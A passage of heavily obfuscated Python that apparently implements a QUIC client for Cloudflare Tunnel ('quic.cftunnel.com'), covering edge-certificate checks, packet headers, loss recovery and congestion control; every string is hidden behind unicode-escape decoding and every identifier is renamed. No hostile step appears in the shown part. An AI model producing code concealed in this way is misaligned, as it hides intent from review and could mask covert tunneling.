        return {codecs.decode('\\u0076\\u0065\\u0072\\u0069\\u0066\\u0069\\u0065\\u0064', 'unicode_escape'): O0_var_1271, codecs.decode('\\u0066\\u0069\\u006e\\u0069\\u0073\\u0068\\u0065\\u0064', 'unicode_escape'): O0_var_1274, codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape'): QuicKeys(self.hash, self.cipher, O0_var_1279), codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape'): QuicKeys(self.hash, self.cipher, O0_var_1280)}

def O0_fn_38(O0_var_1281):
    if not O0_var_1281:
        return codecs.decode('\\u006e\\u006f\\u0020\\u0065\\u0064\\u0067\\u0065\\u0020\\u0063\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065\\u0020\\u0069\\u006e\\u0020\\u0054\\u004c\\u0053\\u0020\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065', 'unicode_escape')
    from cryptography import x509
    O0_var_1282 = x509.load_der_x509_certificate(O0_var_1281)

    def _attr(name, O0_var_1283):
        O0_var_1284 = name.get_attributes_for_oid(O0_var_1283)
        return O0_var_1284[0].value if O0_var_1284 else None
    O0_var_1285 = _attr(O0_var_1282.issuer, x509.oid.NameOID.ORGANIZATION_NAME)
    O0_var_1286 = _attr(O0_var_1282.issuer, x509.oid.NameOID.ORGANIZATIONAL_UNIT_NAME)
    O0_var_1287 = _attr(O0_var_1282.subject, x509.oid.NameOID.COMMON_NAME)
    if O0_var_1285 != codecs.decode('\\u0043\\u006c\\u006f\\u0075\\u0064\\u0046\\u006c\\u0061\\u0072\\u0065\\u002c\\u0020\\u0049\\u006e\\u0063\\u002e', 'unicode_escape'):
        return codecs.decode('\\u0069\\u0073\\u0073\\u0075\\u0065\\u0072\\u0020\\u004f\\u0020\\u006d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % O0_var_1285
    if not str(O0_var_1286 or codecs.decode('', 'unicode_escape')).startswith(codecs.decode('\\u0043\\u006c\\u006f\\u0075\\u0064\\u0046\\u006c\\u0061\\u0072\\u0065\\u0020\\u004f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0020\\u0053\\u0053\\u004c', 'unicode_escape')):
        return codecs.decode('\\u0069\\u0073\\u0073\\u0075\\u0065\\u0072\\u0020\\u004f\\u0055\\u0020\\u006d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % O0_var_1286
    if O0_var_1287 != codecs.decode('\\u0043\\u006c\\u006f\\u0075\\u0064\\u0046\\u006c\\u0061\\u0072\\u0065\\u0020\\u004f\\u0072\\u0069\\u0067\\u0069\\u006e\\u0020\\u0043\\u0065\\u0072\\u0074\\u0069\\u0066\\u0069\\u0063\\u0061\\u0074\\u0065', 'unicode_escape'):
        return codecs.decode('\\u0073\\u0075\\u0062\\u006a\\u0065\\u0063\\u0074\\u0020\\u0043\\u004e\\u0020\\u006d\\u0069\\u0073\\u006d\\u0061\\u0074\\u0063\\u0068\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % O0_var_1287
    try:
        O0_var_1288 = O0_var_1282.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
        O0_var_1289 = O0_var_1288.get_values_for_type(x509.DNSName)
    except x509.ExtensionNotFound:
        O0_var_1289 = []
    O0_var_1290 = codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u002e\\u0063\\u0066\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')
    for O0_var_1291 in O0_var_1289:
        O0_var_1291 = str(O0_var_1291).lower()
        if O0_var_1291 in {O0_var_1290, codecs.decode('\\u0063\\u0066\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')} or (O0_var_1291.startswith(codecs.decode('\\u002a\\u002e', 'unicode_escape')) and O0_var_1290.endswith(O0_var_1291[1:])):
            return None
    return codecs.decode('\\u0053\\u0041\\u004e\\u0020\\u0064\\u006f\\u0065\\u0073\\u0020\\u006e\\u006f\\u0074\\u0020\\u0063\\u006f\\u0076\\u0065\\u0072\\u0020\\u0071\\u0075\\u0069\\u0063\\u002e\\u0063\\u0066\\u0074\\u0075\\u006e\\u006e\\u0065\\u006c\\u002e\\u0063\\u006f\\u006d', 'unicode_escape')

class QuicStream:

    def __init__(self, O0_var_1292, O0_var_1293, O0_var_1294):
        self.connection = O0_var_1292
        self.id = O0_var_1293
        self.initiator = O0_var_1294
        self.O0_fn_107 = QuicByteSender(O0_var_1292)
        self.sent_end = 0
        self.recv = b''
        self.receiver = QuicOffsetBuffer()
        self.ended = False
        self.reset = False
        self.consumed = 0
        self.peer_limit = 0
        self.local_limit = O0_var_1292.local_stream_data
        self.user_data = None

    def write(self, O0_var_1295, O0_var_1296=False):
        self.O0_fn_107.append(O0_var_1295, bool(O0_var_1296))
        self.connection.mark_send_ready(self)

class QuicConnection:

    def __init__(self, host, port, logger, server_name=None, alpn=QUIC_ALPN, idle_timeout=30000, verify_certificate=False):
        self.log = logger
        self.host = host
        self.port = port
        self.server_name = server_name or host
        self.alpn = alpn
        self.max_packet = QUIC_MAX_PACKET
        self.idle_timeout = idle_timeout
        self.keep_alive = 1000
        self.max_inflight = 256
        self.local_max_data = 1 << 22
        self.local_stream_data = 1 << 20
        self.verify_certificate = verify_certificate
        self.on_ready = lambda: None
        self.on_stream = lambda stream: None
        self.on_stream_data = lambda stream, data: None
        self.on_stream_end = lambda stream: None
        self.on_close = lambda err: None
        self.our_cid = secrets.token_bytes(8)
        self.peer_cid = secrets.token_bytes(8)
        self.receive_window = 1 << 20
        self._stopped_flag = False
        self.local_parameters = _quic_encode_transport_parameters([(QUIC_PARAM[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0069\\u0064\\u006c\\u0065\\u005f\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape')], self.idle_timeout), (QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')], self.local_max_data), (QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0069\\u0064\\u0069\\u005f\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape')], self.local_stream_data), (QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0062\\u0069\\u0064\\u0069\\u005f\\u0072\\u0065\\u006d\\u006f\\u0074\\u0065', 'unicode_escape')], self.local_stream_data), (QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061\\u005f\\u0075\\u006e\\u0069', 'unicode_escape')], self.local_stream_data), (QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0062\\u0069\\u0064\\u0069', 'unicode_escape')], 1 << 24), (QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073\\u005f\\u0075\\u006e\\u0069', 'unicode_escape')], 1 << 24), (QUIC_PARAM[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0075\\u0064\\u0070\\u005f\\u0070\\u0061\\u0079\\u006c\\u006f\\u0061\\u0064\\u005f\\u0073\\u0069\\u007a\\u0065', 'unicode_escape')], self.max_packet), (QUIC_PARAM[codecs.decode('\\u0061\\u0063\\u0074\\u0069\\u0076\\u0065\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064\\u005f\\u006c\\u0069\\u006d\\u0069\\u0074', 'unicode_escape')], 8), (QUIC_PARAM[codecs.decode('\\u0069\\u006e\\u0069\\u0074\\u0069\\u0061\\u006c\\u005f\\u0073\\u006f\\u0075\\u0072\\u0063\\u0065\\u005f\\u0063\\u006f\\u006e\\u006e\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u005f\\u0069\\u0064', 'unicode_escape')], self.our_cid)])
        self.tls = QuicTlsClient(self.server_name, self.alpn, self.local_parameters)
        self.sock = None
        self.closed = None
        self.closing = False
        self.close_reason = None
        self.settle = None
        self.handshake_event = threading.Event()
        self.keys = [None, None, None]
        self.app_recv_gens = []
        self.app_send_keys = [None, None]
        self.app_key_phase = 0
        self.pn_send = [0, 0, 0]
        self.largest_recv = [-1, -1, -1]
        self.recv_ranges = [[], [], []]
        self.ack_pending = [False, False, False]
        self.in_flight = [[], [], []]
        self.crypto_send = [QuicByteSender(self) for O0_var_1297 in range(3)]
        self.tls_offsets = [QuicOffsetBuffer() for O0_var_1298 in range(3)]
        self.server_hello = b''
        self.handshake_bytes = b''
        self.streams = {}
        self.send_ready = []
        self.next_local_stream = 0
        self.peer_max_data = 0
        self.peer_stream_remote = 0
        self.peer_stream_local = 0
        self.connection_sent = 0
        self.consumed_total = 0
        self.credit_max_data = False
        self.credit_ready = []
        self.pending_one_off = []
        self.handshake_complete = False
        self.finished_sent = False
        self.confirmed = False
        self.registered = False
        self.registration_failed = False
        self.pto = 250
        self.retransmits = 0
        self.initial_window = 10 * self.max_packet
        self.min_window = 2 * self.max_packet
        self.congestion_window = self.initial_window
        self.slow_start_threshold = float(codecs.decode('\\u0069\\u006e\\u0066', 'unicode_escape'))
        self.max_window = self.max_inflight * self.max_packet
        self.srtt = None
        self.rttvar = None
        self.peer_max_ack_delay = 25
        self.pto_count = 0
        self.k_packet_threshold = 3
        self.last_received = 0.0
        self.last_eliciting = 0.0
        self.ping_pending = False
        self.initial_sent = 0
        self.peer_token = b''
        self.remote_parameters = None
        self.stats = {codecs.decode('\\u0072\\u0078', 'unicode_escape'): 0, codecs.decode('\\u0074\\u0078', 'unicode_escape'): 0, codecs.decode('\\u0072\\u0078\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'): 0, codecs.decode('\\u0074\\u0078\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'): 0, codecs.decode('\\u0064\\u0072\\u006f\\u0070\\u0070\\u0065\\u0064', 'unicode_escape'): 0, codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0073', 'unicode_escape'): 0}
        self._thread = None
        self._finish_timer = None

    @property
    def stopped(self):
        return self._stopped_flag

    @stopped.setter
    def stopped(self, value):
        self._stopped_flag = bool(value)
        if self._stopped_flag and (not self.closed) and (not self.closing):
            self.close(codecs.decode('\\u0072\\u0065\\u0067\\u0069\\u0073\\u0074\\u0072\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064', 'unicode_escape'))

    def connect(self, timeout=20):
        self.settle = self.handshake_event
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.bind((codecs.decode('\\u0030\\u002e\\u0030\\u002e\\u0030\\u002e\\u0030', 'unicode_escape'), 0))
        self.sock.settimeout(0.02)
        O0_var_1299 = socket.getaddrinfo(self.host, self.port, socket.AF_INET, socket.SOCK_DGRAM)[0][4]
        self._send_addr = (O0_var_1299[0], self.port)
        self.keys[QUIC_EPOCH_INITIAL] = O0_fn_36(self.peer_cid, True)
        self.crypto_send[QUIC_EPOCH_INITIAL].append(self.tls.build_client_hello(), False)
        O0_var_1300 = time.time() * 1000
        self.last_received = O0_var_1300
        self.last_eliciting = O0_var_1300
        self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0064\\u0069\\u0061\\u006c\\u0020\\u0025\\u0073\\u003a\\u0025\\u0064\\u0020\\u0061\\u006c\\u0070\\u006e\\u003d\\u0025\\u0073\\u0020\\u0064\\u0063\\u0069\\u0064\\u003d\\u0025\\u0073', 'unicode_escape'), self.host, self.port, self.alpn, self.peer_cid.hex())
        self._thread = threading.Thread(target=self._run_loop, daemon=True, name=codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u002d\\u0063\\u006f\\u006e\\u006e', 'unicode_escape'))
        self._thread.start()
        if not self.handshake_event.wait(timeout):
            if not self.closed:
                self._fail(codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape'))
            raise OSError(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % (self.closed or codecs.decode('\\u0074\\u0069\\u006d\\u0065\\u006f\\u0075\\u0074', 'unicode_escape')))
        if self.closed:
            raise OSError(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape') % self.closed)
        return self

    def _run_loop(self):
        try:
            while not self.closed:
                try:
                    O0_var_1301, O0_var_1302 = self.sock.recvfrom(65536)
                except socket.timeout:
                    O0_var_1301 = None
                except OSError:
                    break
                try:
                    if O0_var_1301:
                        self._on_datagram(O0_var_1301)
                    if not self.closed:
                        self._tick()
                except Exception as exc:
                    self._fail(codecs.decode('\\u0072\\u0065\\u0063\\u0065\\u0069\\u0076\\u0065\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0072', 'unicode_escape') % (exc,))
        finally:
            O0_var_1303 = self.sock
            if O0_var_1303 is not None:
                try:
                    O0_var_1303.close()
                except OSError:
                    pass

    def on_send_progress(self):
        self.retransmits = 0
        self.pto_count = 0

    def open_stream(self):
        O0_var_1304 = QuicStream(self, self.next_local_stream, codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape'))
        self.next_local_stream += 4
        self.streams[O0_var_1304.id] = O0_var_1304
        return O0_var_1304

    def send_data(self, O0_var_1305, O0_var_1306, O0_var_1307=False):
        O0_var_1308 = self.streams.get(O0_var_1305)
        if O0_var_1308 is None:
            raise ValueError(codecs.decode('\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0020\\u0025\\u0064', 'unicode_escape') % O0_var_1305)
        O0_var_1308.write(O0_var_1306, O0_var_1307)

    def mark_send_ready(self, O0_var_1309):
        if O0_var_1309 not in self.send_ready:
            self.send_ready.append(O0_var_1309)

    def close(self, reason=None):
        if self.closed:
            return
        self.closing = True
        self.close_reason = reason or codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape')
        self._tick()
        self._finish_timer = threading.Timer(0.2, self._finish, args=(None,))
        self._finish_timer.daemon = True
        self._finish_timer.start()

    def _tick(self):
        if self.closed:
            return
        O0_var_1310 = time.time() * 1000
        self._check_loss(O0_var_1310)
        if self.keep_alive and self.handshake_complete and (O0_var_1310 - self.last_eliciting >= self.keep_alive):
            self.ping_pending = True
        O0_var_1311 = 0
        while O0_var_1311 < 16 and self._total_in_flight() < self.max_inflight and (self._in_flight_bytes() < self._send_window() or self._ack_due() or self.closing):
            O0_var_1312 = self._build_packet()
            if O0_var_1312 is None:
                break
            self._transmit(O0_var_1312)
            O0_var_1311 += 1
        if O0_var_1310 - self.last_received > max(self.idle_timeout, 15000):
            self._fail(codecs.decode('\\u0070\\u0065\\u0065\\u0072\\u0020\\u0069\\u0064\\u006c\\u0065\\u0020\\u0066\\u006f\\u0072\\u0020\\u0025\\u0064\\u006d\\u0073', 'unicode_escape') % int(O0_var_1310 - self.last_received))

    def _total_in_flight(self):
        return sum((len(self.in_flight[O0_var_1313]) for O0_var_1313 in range(3)))

    def _ack_due(self):
        for O0_var_1314 in range(3):
            if self.keys[O0_var_1314] is not None and self.ack_pending[O0_var_1314] and self.recv_ranges[O0_var_1314]:
                return True
        return False

    def _in_flight_bytes(self):
        return sum((O0_var_1316[codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')] for O0_var_1315 in range(3) for O0_var_1316 in self.in_flight[O0_var_1315]))

    def _send_window(self):
        return self.congestion_window if self.handshake_complete else float(codecs.decode('\\u0069\\u006e\\u0066', 'unicode_escape'))

    def _pto_duration(self):
        return max(self.pto * 2 ** self.pto_count, 20)

    def _record_rtt_sample(self, O0_var_1317):
        if self.srtt is None:
            self.srtt = O0_var_1317
            self.rttvar = O0_var_1317 / 2
        else:
            self.rttvar = (self.rttvar * 3 + abs(self.srtt - O0_var_1317)) / 4
            self.srtt = (self.srtt * 7 + O0_var_1317) / 8
        self.pto = round(self.srtt + 4 * self.rttvar + self.peer_max_ack_delay)

    def _on_loss(self, O0_var_1318):
        self.slow_start_threshold = max(self.congestion_window // 2, 2 * self.min_window)
        self.congestion_window = self.min_window

    def _check_loss(self, O0_var_1319):
        for O0_var_1320 in range(3):
            O0_var_1321 = self.in_flight[O0_var_1320]
            if not O0_var_1321:
                continue
            if O0_var_1319 - O0_var_1321[0][codecs.decode('\\u0074\\u0069\\u006d\\u0065', 'unicode_escape')] < self._pto_duration():
                continue
            O0_var_1322 = O0_var_1321[0]
            self.in_flight[O0_var_1320] = O0_var_1321[1:]
            self._return_lost(O0_var_1320, O0_var_1322)
            self.retransmits += 1
            self.stats[codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0073', 'unicode_escape')] += 1
            self.pto_count += 1
            if self.retransmits > 24:
                self._fail(codecs.decode('\\u006e\\u006f\\u0020\\u0072\\u0065\\u0073\\u0070\\u006f\\u006e\\u0073\\u0065\\u0020\\u0061\\u0066\\u0074\\u0065\\u0072\\u0020\\u0025\\u0064\\u0020\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0073', 'unicode_escape') % self.retransmits)
                return

    def _return_lost(self, O0_var_1323, O0_var_1324):
        if O0_var_1324[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')]:
            self.crypto_send[O0_var_1323].loss_ranges([O0_var_1324[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')]])
        for O0_var_1325 in O0_var_1324[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape')]:
            O0_var_1325[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].send.loss_ranges([{codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1325[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1325[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]}])
            if O0_var_1325[codecs.decode('\\u0066\\u0069\\u006e', 'unicode_escape')]:
                O0_var_1325[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')].send.loss_ranges([{codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1325[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1325[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')], codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): 0, codecs.decode('\\u0066\\u0069\\u006e', 'unicode_escape'): True}])
            self.mark_send_ready(O0_var_1325[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')])

    def _discard_epoch(self, O0_var_1326, reason):
        if self.keys[O0_var_1326] is None:
            return
        self.keys[O0_var_1326] = None
        self.in_flight[O0_var_1326] = []
        self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0064\\u0069\\u0073\\u0063\\u0061\\u0072\\u0064\\u0065\\u0064\\u0020\\u0025\\u0073\\u0020\\u006b\\u0065\\u0079\\u0073\\u0020\\u0028\\u0025\\u0073\\u0029', 'unicode_escape'), QUIC_EPOCH_NAMES[O0_var_1326], reason)

    def _flush_handshake_ack(self):
        O0_var_1327 = QUIC_EPOCH_HANDSHAKE
        O0_var_1328 = self.keys[O0_var_1327]
        if O0_var_1328 is None or not self.ack_pending[O0_var_1327] or (not self.recv_ranges[O0_var_1327]):
            return
        O0_var_1329 = _quic_encode_ack(self.recv_ranges[O0_var_1327][-16:])
        self.ack_pending[O0_var_1327] = False
        O0_var_1330 = self.pn_send[O0_var_1327]
        self.pn_send[O0_var_1327] += 1
        O0_var_1331 = self._header(O0_var_1327, QUIC_PN_LEN + len(O0_var_1329) + 16, O0_var_1330)
        O0_var_1332 = O0_var_1331[codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072', 'unicode_escape')] + O0_var_1331[codecs.decode('\\u0070\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')]
        O0_var_1333 = O0_var_1332 + O0_var_1328[codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape')].seal(O0_var_1330, O0_var_1332, O0_var_1329)
        O0_var_1334 = _quic_apply_protection(O0_var_1328[codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape')], O0_var_1333, O0_var_1331[codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape')], O0_var_1331[codecs.decode('\\u006c\\u006f\\u006e\\u0067', 'unicode_escape')])
        if O0_var_1334 is None:
            self.ack_pending[O0_var_1327] = True
            return
        self._transmit({codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape'): O0_var_1327, codecs.decode('\\u0070\\u0061\\u0063\\u006b\\u0065\\u0074', 'unicode_escape'): O0_var_1334, codecs.decode('\\u0070\\u006e', 'unicode_escape'): O0_var_1330, codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape'): {codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape'): None, codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape'): []}, codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0065\\u006c\\u0069\\u0063\\u0069\\u0074\\u0069\\u006e\\u0067', 'unicode_escape'): False})

    def _confirm_handshake(self):
        if self.confirmed or not self.handshake_complete or (not self.finished_sent):
            return
        self._flush_handshake_ack()
        self.confirmed = True
        self._discard_epoch(QUIC_EPOCH_HANDSHAKE, codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u0063\\u006f\\u006e\\u0066\\u0069\\u0072\\u006d\\u0065\\u0064', 'unicode_escape'))
        self._discard_epoch(QUIC_EPOCH_INITIAL, codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u0063\\u006f\\u006e\\u0066\\u0069\\u0072\\u006d\\u0065\\u0064', 'unicode_escape'))

    def _header_overhead(self, O0_var_1335):
        O0_var_1336 = 16
        if O0_var_1335 == QUIC_EPOCH_APPLICATION:
            return 1 + len(self.peer_cid) + QUIC_PN_LEN + O0_var_1336
        if O0_var_1335 == QUIC_EPOCH_HANDSHAKE:
            return 1 + 4 + 1 + len(self.peer_cid) + 1 + len(self.our_cid) + 2 + QUIC_PN_LEN + O0_var_1336
        return 1 + 4 + 1 + len(self.peer_cid) + 1 + len(self.our_cid) + O0_fn_31(len(self.peer_token)) + len(self.peer_token) + 2 + QUIC_PN_LEN + O0_var_1336

    def _header(self, O0_var_1337, O0_var_1338, O0_var_1339):
        O0_var_1340 = O0_var_1339.to_bytes(QUIC_PN_LEN, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        if O0_var_1337 == QUIC_EPOCH_APPLICATION:
            O0_var_1341 = 64 | self.app_key_phase << 2 | QUIC_PN_LEN - 1
            O0_var_1342 = bytes([O0_var_1341]) + self.peer_cid
            return {codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072', 'unicode_escape'): O0_var_1342, codecs.decode('\\u0070\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'): O0_var_1340, codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape'): 1 + len(self.peer_cid), codecs.decode('\\u006c\\u006f\\u006e\\u0067', 'unicode_escape'): False}
        O0_var_1343 = 0 if O0_var_1337 == QUIC_EPOCH_INITIAL else 2
        O0_var_1344 = bytearray([192 | O0_var_1343 << 4 | QUIC_PN_LEN - 1])
        O0_var_1344 += QUIC_VERSION.to_bytes(4, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1344.append(len(self.peer_cid))
        O0_var_1344 += self.peer_cid
        if O0_var_1337 == QUIC_EPOCH_INITIAL:
            O0_var_1344.append(len(self.our_cid))
            O0_var_1344 += self.our_cid
            O0_var_1344 += O0_fn_32(len(self.peer_token))
            if self.peer_token:
                O0_var_1344 += self.peer_token
        else:
            O0_var_1344.append(0)
        O0_var_1344 += (16384 | O0_var_1338).to_bytes(2, codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1342 = bytes(O0_var_1344)
        return {codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072', 'unicode_escape'): O0_var_1342, codecs.decode('\\u0070\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'): O0_var_1340, codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape'): len(O0_var_1342), codecs.decode('\\u006c\\u006f\\u006e\\u0067', 'unicode_escape'): True}

    def _pick_epoch(self):
        for O0_var_1345 in (QUIC_EPOCH_INITIAL, QUIC_EPOCH_HANDSHAKE, QUIC_EPOCH_APPLICATION):
            if self.keys[O0_var_1345] is None:
                continue
            if self.ack_pending[O0_var_1345] and self.recv_ranges[O0_var_1345]:
                return O0_var_1345
            if any((O0_var_1346[codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape')] == O0_var_1345 for O0_var_1346 in self.pending_one_off)):
                return O0_var_1345
            if self.crypto_send[O0_var_1345].pending:
                return O0_var_1345
            if O0_var_1345 == QUIC_EPOCH_APPLICATION and (self.send_ready or self.credit_ready or self.ping_pending or self.closing):
                return O0_var_1345
        return -1

    def _build_packet(self):
        O0_var_1347 = self._pick_epoch()
        if O0_var_1347 < 0:
            return None
        O0_var_1348 = self.max_packet - self._header_overhead(O0_var_1347)
        if O0_var_1348 < 16:
            return None
        O0_var_1349 = []
        O0_var_1350 = {codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape'): None, codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape'): [], codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape'): False, codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0069\\u006e\\u0067', 'unicode_escape'): False, codecs.decode('\\u006f\\u006e\\u0065\\u005f\\u006f\\u0066\\u0066', 'unicode_escape'): False}
        if self.ack_pending[O0_var_1347] and self.recv_ranges[O0_var_1347]:
            O0_var_1351 = _quic_encode_ack(self.recv_ranges[O0_var_1347][-16:])
            O0_var_1349.append(O0_var_1351)
            O0_var_1348 -= len(O0_var_1351)
            self.ack_pending[O0_var_1347] = False
        for O0_var_1352 in [O0_var_1352 for O0_var_1352 in self.pending_one_off if O0_var_1352[codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape')] == O0_var_1347]:
            if len(O0_var_1352[codecs.decode('\\u0066\\u0072\\u0061\\u006d\\u0065', 'unicode_escape')]) > O0_var_1348 - 16:
                break
            O0_var_1349.append(O0_var_1352[codecs.decode('\\u0066\\u0072\\u0061\\u006d\\u0065', 'unicode_escape')])
            O0_var_1348 -= len(O0_var_1352[codecs.decode('\\u0066\\u0072\\u0061\\u006d\\u0065', 'unicode_escape')])
            self.pending_one_off.remove(O0_var_1352)
            O0_var_1350[codecs.decode('\\u006f\\u006e\\u0065\\u005f\\u006f\\u0066\\u0066', 'unicode_escape')] = True
